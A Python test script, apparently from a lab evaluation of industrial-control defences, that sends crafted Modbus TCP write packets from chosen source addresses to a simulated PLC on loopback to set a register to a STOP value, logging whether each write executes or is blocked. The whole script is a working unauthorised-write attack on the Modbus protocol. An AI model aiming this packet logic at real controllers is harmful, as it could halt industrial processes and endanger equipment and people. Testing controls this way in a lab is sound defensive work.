import sys
import socket
import struct
import time
from datetime import datetime

SPOOF_MODE = "--spoof" in sys.argv
ATTACKER_IP = "127.0.0.11" if SPOOF_MODE else "127.0.0.12"
PLC_IP = "127.0.0.10"
PLC_PORT = 5020

args = [a for a in sys.argv[1:] if not a.startswith("--")]
ATTACK_LOG = f"../05_evidence/{args[0]}" if args else "../05_evidence/attacker_timestamps.csv"

def run_attack():
	with open(ATTACK_LOG, "w", encoding="utf-8") as f:
		f.write("attempt_id,tid,src_ip,send_timestamp_ms,iso_time,plc_response\n")
	
	mode_label = "НЕГАТИВНИЙ ТЕСТ (компрометація 127.0.0.11)" if SPOOF_MODE else f"АТАКА R-03 з {ATTACKER_IP}"
	print(f"[ATTACKER] Старт: {mode_label} на {PLC_IP}:{PLC_PORT} ...")
	
	attempts = 1 if SPOOF_MODE else 5
	for attempt in range(1, attempts + 1):
		tid = (900 + attempt) if SPOOF_MODE else (100 + attempt)
		sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
		sock.settimeout(2.0)
		sock.bind((ATTACKER_IP, 0))
		sock.connect((PLC_IP, PLC_PORT))
		
		# Формується зловмисний пакет Modbus TCP: FC=06 (Write Single Register), регістр 0, значення 0 (STOP)
		packet = struct.pack(">HHHBBHH", tid, 0, 6, 1, 6, 0, 0)
		
		send_ms = time.time() * 1000.0
		iso_now = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
		sock.sendall(packet)
		
		try:
			resp = sock.recv(1024)
			if len(resp) >= 9 and resp[7] == 0x86:
				resp_status = f"BLOCKED_EXCEPTION_0x{resp[8]:02X}"
			elif len(resp) >= 12 and resp[7] == 0x06:
				resp_status = "EXECUTED_OK"
			else:
				resp_status = "UNKNOWN_RESP"
		except socket.timeout:
			resp_status = "TIMEOUT"
		sock.close()
		
		print(f"[{iso_now}] [TRY #{attempt} | TID={tid}] Надіслано FC=06 з {ATTACKER_IP} -> Відповідь PLC: {resp_status}")
		with open(ATTACK_LOG, "a", encoding="utf-8") as f:
			f.write(f"{attempt},{tid},{ATTACKER_IP},{send_ms:.3f},{iso_now},{resp_status}\n")
		
		if attempt < attempts:
			time.sleep(2.0)
	print(f"[ATTACKER] Завершено. Лог збережено у {ATTACK_LOG}")

if __name__ == "__main__":
	run_attack()
